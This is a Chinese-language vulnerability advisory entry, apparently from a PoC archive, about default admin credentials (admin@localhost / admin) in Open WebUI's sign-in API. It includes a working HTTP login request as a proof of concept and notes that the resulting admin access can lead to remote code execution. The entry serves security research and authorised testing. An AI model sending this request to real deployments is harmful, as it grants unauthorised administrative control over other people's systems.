---
title: Open WebUI /api/v1/auths/signin 默认口令漏洞
cve: ''
severity: 严重
type: 默认口令
vendor: ''
product: Open
published: '2026-04-17'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/CoP0haj-pq-GFleGqW0UMiBErsn_RazdWgAJv1msDioQYGDLsb6BF5Kz4vJYofTS9NxIEigFtFeZvCv8I7zTd_j2HHPPJMcggOg14oc
references:
- https://pentest-tools.com/vulnerabilities-exploits/open-webui-default-login_28155
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/openwebui/openwebui-default-login.yaml
- https://docs.openwebui.com/getting-started/advanced-topics/hardening/
- https://github.com/open-webui/open-webui/discussions/11023
- https://avd.aliyun.com/detail?id=AVD-2024-12537
---

# Open WebUI /api/v1/auths/signin 默认口令漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CoP0haj-pq-GFleGqW0UMiBErsn_RazdWgAJv1msDioQYGDLsb6BF5Kz4vJYofTS9NxIEigFtFeZvCv8I7zTd_j2HHPPJMcggOg14oc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：默认口令
- **影响产品**：Open
- **收录日期**：2026-04-17
- **PoC 状态**：Public

## 描述

Open WebUI 是一个基于大语言模型（LLM）的开放源代码 Web 用户界面，专为 AI 应用开发和部署设计。该产品提供完整的 AI 对话管理功能，包括模型管理、对话历史、API 密钥管理、用户权限控制和工具自定义等核心模块。Open WebUI 支持 OpenAI、Anthropic、Llama 等多种 LLM 模型，提供直观的聊天界面和强大的 API 集成能力，广泛应用于 AI 应用开发、智能客服、内容生成和代码辅助等场景。Open WebUI 的 /api/v1/auths/signin 接口存在默认口令漏洞，系统使用了预设的默认管理员凭证（用户名 admin@localhost，密码 admin），攻击者可直接使用这些凭据登录系统，获取管理权限，并可通过自定义工具功能实现远程代码执行。

## PoC

```http
POST /api/v1/auths/signin HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:75.0) Gecko/20100101 Firefox/75.0
Connection: close
Content-Length: 49
Content-Type: application/json
Accept-Encoding: gzip

{"email": "admin@localhost", "password": "admin"}
```

独立文件：[`pocs/2026/2026_open-webui-api-v1-auths-signin-默认口令漏洞.http`](../../pocs/2026/2026_open-webui-api-v1-auths-signin-默认口令漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://pentest-tools.com/vulnerabilities-exploits/open-webui-default-login_28155
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/openwebui/openwebui-default-login.yaml
- https://docs.openwebui.com/getting-started/advanced-topics/hardening/
- https://github.com/open-webui/open-webui/discussions/11023
- https://avd.aliyun.com/detail?id=AVD-2024-12537
